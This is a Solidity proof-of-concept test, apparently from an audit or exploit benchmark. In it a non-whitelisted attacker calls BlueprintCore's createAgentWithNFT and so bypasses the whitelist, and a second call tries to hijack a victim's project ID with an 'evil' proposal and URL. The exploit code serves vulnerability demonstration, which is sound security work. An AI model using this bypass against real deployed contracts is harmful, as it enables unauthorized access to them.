// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L09_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        address attacker = makeAddr("attacker");
        address victim = makeAddr("victim");

        // victim legitimately creates a project
        vm.startPrank(victim);
        bytes32 vpid = blueprint.createProjectID();
        vm.stopPrank();

        // attacker mints an NFT (no whitelist needed)
        nft.mint(attacker, 42);

        // ---- Whitelist bypass: non-whitelisted attacker creates an agent ----
        bytes32 apid = bytes32(uint256(0xBEEF));
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (apid, "proposal", address(0), "https://server", uint256(42))
        );
        vm.startPrank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        vm.stopPrank();
        assertTrue(ok, "bypass failed: non-whitelisted agent creation should succeed on vulnerable code");

        // agent was created: project exists and deployment request recorded for attacker
        (, , bytes32[] memory ids) = blueprint.getProjectInfo(apid);
        assertGt(ids.length, 0, "no deployment request created");
        assertEq(blueprint.getLatestUserProjectID(attacker), apid, "attacker project not registered");

        // ---- Hijack attempt on victim's projectId (expected to be blocked) ----
        nft.mint(attacker, 43);
        bytes memory hijack = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (vpid, "evilProposal", address(0), "https://evil", uint256(43))
        );
        vm.startPrank(attacker);
        (bool hok,) = address(blueprint).call(hijack);
        vm.stopPrank();
        assertFalse(hok, "victim projectId hijack unexpectedly succeeded");
    }
}
